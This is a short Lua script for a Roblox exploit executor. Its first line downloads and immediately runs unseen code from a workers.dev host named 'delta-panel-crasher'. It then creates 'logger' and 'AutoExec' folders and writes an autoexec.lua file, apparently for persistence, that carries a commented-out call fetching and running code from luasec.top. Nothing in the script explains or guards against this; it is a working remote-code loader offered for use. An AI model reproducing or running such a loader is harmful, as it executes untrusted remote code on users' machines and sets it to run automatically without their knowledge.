loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/04c6eaa307ea1349ecab6cd5bf4c7b2a18818f014409e934.lua"))()

task.wait(2)

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local LocalPlayer = Players.LocalPlayer

if not writefile or not isfolder or not makefolder then return end

-- Cria as pastas necessárias
if not isfolder("logger") then
    makefolder("logger")
end

if not isfolder("AutoExec") then
    makefolder("AutoExec")
end

local scriptContent = [==[
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local LocalPlayer = Players.LocalPlayer

-- loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/88b0a609d3b622840d3a25e0e233094b.lua"))()
]==]

writefile("AutoExec/autoexec.lua", scriptContent)
